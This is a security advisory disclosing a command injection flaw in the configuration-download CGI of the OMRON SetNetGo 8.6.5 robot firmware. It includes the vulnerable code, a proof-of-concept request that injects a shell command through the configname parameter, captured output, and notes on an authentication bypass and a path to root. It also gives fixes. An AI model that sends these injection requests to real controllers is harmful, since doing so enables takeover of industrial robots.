# [CVE-TBD] OMRON SetNetGo 8.6.5 Command Injection

## VulDB Submission Fields

- Vendor: OMRON
- Product: SetNetGo
- Version or Commit: 8.6.5
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/omron-setnetgo/02-downloadconfigurationset-configname-command-injection
- Description:

```
An OS command injection vulnerability was discovered in OMRON SetNetGo 8.6.5. The CGI endpoint /cgi-bin/downloadConfigurationSet.cgi reads the request parameter configname and interpolates it without any validation into a shell command: system("tar -C $Conf{configSetsDir} -zcf /mnt/rdsys/var/www/tmp/$configSet.tgz $configSet"). Because the value is placed unquoted into a string executed by the shell, an attacker who supplies shell metacharacters executes arbitrary commands with the privileges of the web server user (www-data). Reproduction: GET /cgi-bin/downloadConfigurationSet.cgi?configname=x%3Bid%3By returns HTTP 200 and the response body contains the output of id, for example uid=33(www-data) gid=33(www-data). On the maintenance Ethernet interface, which SetNetGo exposes without a password by design, the request needs no credentials at all; on the password protected management interfaces it requires valid credentials, and the separate OPTIONS authentication bypass in the same lighttpd configuration removes that requirement. The issue affects every product sharing the SetNetGo 8.6.5 image and allows an attacker on the adjacent network to execute commands as www-data, which can be escalated to root through the world-writable control file handling of the root SetNetGo daemon. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

### Summary

`/cgi-bin/downloadConfigurationSet.cgi` builds a configuration-set download archive by
calling `tar` through a shell. The archive name is taken directly from the `configname`
request parameter and is concatenated into the command string without validation or
quoting. Shell metacharacters in `configname` therefore break out of the `tar` invocation
and run arbitrary commands as the web server user.

### Affected Product and Firmware

- Vendor: OMRON
- Product: SetNetGo Robot Runtime (SetNetGo OS), image `Robot-8.6.5`
- Version: 8.6.5 (build HEAD-5bf0c31)
- Artifact SHA-256: `59c58d307ea5efd296918f1617336362f28444d6518c70e485cc654d6d600d45`
- Inner `initrd.img` MD5: `4553881b1f040f191bef0128d4a39ad5`
- Shared by: LD-250/LD-90/LD-60 class (MTX_LDv3, MTX_LD250v3, MTX_LDv2, MTX_LD250),
  OL-450, MD-650, MD-900, HD-1500, EM2100, Virtual Fleet Manager.
- Web stack: lighttpd 1.4.67, Perl 5.34.3 CGI.

### Vulnerability Details and Root Cause

`/var/www/cgi-bin/downloadConfigurationSet.cgi`:

```
14  $form = $ENV{'QUERY_STRING'};
15  my %formInputs = &parseInput();
16  if ( $formInputs{'current'} eq "1" ) { $getCurrent = 1; }
19  $configSet = $formInputs{'configname'};
...
49  else {
52    system("tar -C $Conf{configSetsDir} -zcf /mnt/rdsys/var/www/tmp/$configSet.tgz $configSet");
53    open (CONFIGFILE, "</mnt/rdsys/var/www/tmp/$configSet.tgz");
```

`$configSet` is used twice as a shell word inside a double-quoted Perl string passed to
`system()`. No character class, length limit, path check or quoting is applied, so a value
such as `x;id;y` produces the shell command

```
tar -C /usr/local/sngConfig/configSets -zcf /mnt/rdsys/var/www/tmp/x;id;y.tgz x;id;y
```

and the shell executes `id` between the `;` separators. The command's standard output is
inherited by the CGI process, so the result is returned in the HTTP response body.

The same pattern is present in lines 53-56: the archive path is reopened with
`open(CONFIGFILE, "</mnt/rdsys/var/www/tmp/$configSet.tgz")`, which additionally allows an
attacker to make the script read an arbitrary file by choosing a `configname` containing
`../` sequences (this second issue is a consequence of the same missing validation and is
not counted separately).

### Vulnerable Component / Function / Call Chain

```
GET /cgi-bin/downloadConfigurationSet.cgi?configname=<payload>
  -> mod_cgi (cgi.assign "" => "", 10-cgi.conf)
  -> downloadConfigurationSet.cgi:19   $configSet = $formInputs{'configname'}
  -> downloadConfigurationSet.cgi:52   system("tar ... $configSet.tgz $configSet")
  -> /bin/sh -c "tar ... ; <payload> ; ..."
  -> command executed as www-data (uid 33)
```

### Authentication Requirements and Attack Conditions

- Management interface (port 443, basic auth): valid credentials are required for a `GET`
  request; the unauthenticated `OPTIONS` method removes that requirement.
- Maintenance/console interface: no credentials are required by design (SetNetGo
  documentation: "Access to the SetNetGo OS is always enabled on this interface, and does
  not require a password"). The vulnerable endpoint is reachable there without
  authentication.
- Position: any host that can reach the interface (adjacent network, or physically
  connected to the maintenance port).

### Proof of Concept and Reproduction

Authenticated variant on a password protected management interface:

```
GET /cgi-bin/downloadConfigurationSet.cgi?configname=x%3Bid%3By HTTP/1.1
Host: <host>
Authorization: Basic <base64(user:password)>

```

No-credential variant on the maintenance interface:

```
GET /cgi-bin/downloadConfigurationSet.cgi?configname=x%3Bid%3By HTTP/1.1
Host: <host>

```

`configname=x%3Bid%3By` decodes to `x;id;y`.

Expected response: `HTTP/1.1 200 OK` with the output of `id` embedded in the body, for
example:

```
uid=33(www-data) gid=33(www-data) groups=33(www-data),1004(postgres)
uid=33(www-data) gid=33(www-data) groups=33(www-data),1004(postgres)
Content-Disposition: attachment; filename=x;id;y.tgz
```

The `id` output appears twice because the injected text occurs both in the archive path
argument and in the trailing directory argument of `tar`.

Control: a request with an ordinary name, e.g. `?configname=snapshot`, returns normal
`tar` behaviour and no command output.

### Observed Results and Evidence

```
--- authenticated request (management interface) ---
uid=33(www-data) gid=33(www-data) groups=33(www-data),1004(postgres)
uid=33(www-data) gid=33(www-data) groups=33(www-data),1004(postgres)
Content-Disposition: attachment; filename=x;id;y.tgz

--- unauthenticated request (console-style interface) ---
uid=33(www-data) gid=33(www-data) groups=33(www-data),1004(postgres)
uid=33(www-data) gid=33(www-data) groups=33(www-data),1004(postgres)
Content-Disposition: attachment; filename=x;id;y.tgz
```

### Security Impact

Arbitrary command execution as `www-data`, unauthenticated on the maintenance interface
and authenticated on the management interface. The web server user can write the SetNetGo
configuration partitions (`/usr/local/sngConfig` is mounted world-writable) and can write
control files below the world-writable `/mnt/tmp` tmpfs that the root daemon
`sngSystemMonitor` consumes, which provides a direct path to root. An attacker can therefore
obtain persistent administrative control of the robot controller, alter fleet connectivity,
or install a modified runtime.

### CWE and CVSS Vector

- CWE-78: Improper Neutralization of Special Elements used in an OS Command
- CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H — 8.8 (High)
  (scored for the unauthenticated maintenance interface; the management interface variant
  requires credentials and is therefore PR:L)

### Related CVEs / Novelty Analysis

- CVE-2026-109618 / CVE-2026-109619 (OMRON advisory ORS-SA-2026-001, "PHP2Shell") concern
  the PHP interpreter shipped in earlier releases and are unrelated.
- No public advisory, CVE or exploit describing command injection in the SetNetGo
  configuration-set download was found.
- The code base validates ports and integers with `int()` or `/^\d+$/` in several sibling
  handlers (for example `autoTest.cgi`, `updateTCPPorts.cgi`), which shows that the
  omission here is a local defect rather than an intentional design decision.

### Suggested Remediation

- Validate `configname` against an allow-list of existing configuration-set directory
  names, and reject anything outside `[A-Za-z0-9._-]`.
- Avoid the shell entirely: use `File::Path`/`Archive::Tar` or `system('tar', '-C', $dir,
  '-zcf', $out, $name)` with a list argument and no shell.
- Quote and canonicalise the path used by the subsequent `open`.

### Disclosure Status

Reported to the vendor through the coordinated disclosure process; CVE ID requested
(`CVE-TBD`). This directory is the public advisory.
